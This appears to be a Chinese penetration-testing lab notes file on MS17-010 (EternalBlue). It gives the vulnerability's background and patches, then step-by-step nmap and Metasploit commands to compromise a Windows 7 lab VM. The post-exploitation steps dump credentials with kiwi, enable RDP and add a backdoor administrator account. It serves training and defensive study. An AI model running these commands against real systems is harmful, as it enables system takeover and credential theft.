# 1、关于漏洞
## 编号 :MS17-010(微软官方安全公告编号)
## 类型 :远程代码执行(RCE,Remote Code Execution)
## 影响协议 :SMBv1(Server Message Block version 1,服务器消息块协议第一版);局域网文件共享和打印机共享的通信协议
## 风险 :高危/严重
## 影响范围 :Windows NT系列操作系统(Windows XP、7、8,Server 2003、2008、2012等)
## 利用端口 :TCP 445、139
## 原理 :利用SMBv1协议特制请求时的`缓冲区溢出漏洞`,攻击者无需用户名密码即可远程控制目标;漏洞存在于Windows SMBv1服务器的`srv.sys`内核驱动文件中
## 危害 
### (1)系统完全被控 :获取系统级最高权限
### (2)植入恶意软件 :如勒索病毒、挖矿木马、后门等
### (3)蠕虫式传播 :可在内网中自我复制传播
## 著名事件 :WannaCry勒索病毒、NotPetya勒索病毒
## 防护 
### (1)安装补丁 :KB4012212或KB4012215
### (2)关闭端口 :在防火墙禁用135、139、445端口的外部访问
### (3)升级协议 :禁用老旧的SMBv1协议,升级至SMBv2或v3


# 2、环境搭建
## (1)配置win7
## 这里win7的ip为192.168.254.130
![alt text](../img-4/image-21.png)
## 关闭防火墙
![alt text](../img-4/image-19.png)
## 关闭自动更新
![alt text](../img-4/image-20.png)
## 检查是否开启445、139端口,因为这两个端口是漏洞利用的关键
## `netstat -ano | findstr "445"`
## `netstat -ano | findstr "139"`
![alt text](../img-4/image-24.png)
## 检查win7配置以及是否打了补丁(MS17-010的补丁为KB4012212或KB4012215),可以看到还没有打补丁
## `systeminfo`
![alt text](../img-4/image-22.png)
## 也可以用下面这条命令查看,没有输出说明未打补丁
## `wmic qfe get hotfixid | find "KB4012212"`
![alt text](../img-4/image-23.png)
```
 其他系统补丁编号
Windows Vista / Server 2008：KB4012598
Windows 8.1 / Server 2012 R2：KB4012213或KB4012216
Windows Server 2012：KB4012214或KB4012217
Windows 10 1507：KB4012606
Windows 10 1511：KB4013198
Windows 10 1607 / Server 2016：KB4013429
```

# 3、漏洞探测
## 在kali里查看靶机是否开放139、445端口,可以看到已开放
## `nmap -sV 192.168.254.130`
![alt text](../img-4/image-25.png)
## 使用nmap运行所有与漏洞检测相关的nmap脚本
## `nmap --script=vuln 192.168.254.130`
### `--script=vuln` :启用所有分类为'漏洞'的NSE脚本
![alt text](../img-4/image-26.png)

# 3、渗透
## (1)启动msfconsole
## `msfconsole`
![alt text](../img-4/image-27.png)
## 查找ms17-010攻击模块
## `search ms17-010`
![alt text](../img-4/image-28.png)
## 这里使用模块24对目标主机进行扫描
## `use 24`
![alt text](../img-4/image-29.png)
## 显示配置选项
## `show options`
![alt text](../img-4/image-30.png)
## 看到RHOSTS的Required处显示Yes,说明需要配置靶机ip
## `set rhosts 192.168.254.130`
![alt text](../img-4/image-31.png)
## 设置完后直接运行,发现存在MS17-010
## `run/exploit`
![alt text](../img-4/image-32.png)
## 进行exp,就是search显示的那些模块,这里用的是第0个模块
## `use exploit/windows/smb/ms17_010_eternalblue`
![alt text](../img-4/image-33.png)
## 查看选项
## `show options`
![alt text](../img-4/image-35.png)
## 设置靶机ip
## `set rhosts 192.168.254.130`
![alt text](../img-4/image-34.png)
## 查看payload
## `show payloads`
![alt text](../img-4/image-36.png)
## 设置payload;如果虚拟机用的是NAT模式,payload需要设置为第26个(bind_tcp),桥接模式需要设置为第29个(reverse_http)
## `set payload payload/windows/x64/meterpreter/bind_tcp`
![alt text](../img-4/image-37.png)
## 设置成功后运行,可以看到'msf'->'meterpreter'
## `run/exploit`
![alt text](../img-4/image-38.png)
## (2)meterpreter命令
## 截屏靶机界面
## `screenshot`
![alt text](../img-4/image-39.png)
## 可以看到漏洞利用成功
![alt text](../img-4/image-40.png)
## 查看空闲时间;配合查看远程用户的空闲时长,减小远程登录被发现的风险,登录rdp会把对方顶掉 
## `idletime`
![alt text](../img-4/image-49.png)
## 开启远程桌面连接,不开的话后面运行mstsc连不上;这里在kali里打开,用windows的话命令有些复杂
## `run /post/windows/manage/enable_rdp`
![alt text](../img-4/image-48.png)
## 抓取密码
## `load kiwi`
![alt text](../img-4/image-45.png)
## `creds_all`
![alt text](../img-4/image-50.png)
## 还可以拿到靶机shell
## `shell`
![alt text](../img-4/image-41.png)
## 看到乱码,可以将Windows命令提示符的字符编码设置为UTF-8解决乱码问题
## `chcp 65001`
### chcp(change code page) :更改代码页
### 65001 :UTF-8编码的代码页编号
![alt text](../img-4/image-42.png)

# 4、提权
## 创建一个新用户,需要注意密码复杂度
## `net user y 123456Aa. /add`
### y :用户名
### 123456Aa. :密码
![alt text](../img-4/image-43.png)
## 将创建好的用户添加进超级管理组
## `net localgroup Administrators y /add`
![alt text](../img-4/image-44.png)
## 在主机上使用远程桌面连接(mstsc),输入靶机ip和新建用户名、密码
![alt text](../img-4/image-46.png)
## 成功进入
![alt text](../img-4/image-47.png)



# 5、补充
# kiwi
## Mimikatz在Meterpreter中的移植版/集成模块
## `load kiwi` :加载kiwi模块来导出Windows明文密码或哈希(前提是拿到SYSTEM权限的meterpreter会话)
## `creds_all` :提取所有明文密码/hash
## `lsa_dump_sam` :导出SAM哈希
## `lsa_dump_secrets` :导出LSA secrets
## `kerberos_ticket_list` :列出Kerberos票据
## `wifi_list` :列出保存的WIFI密码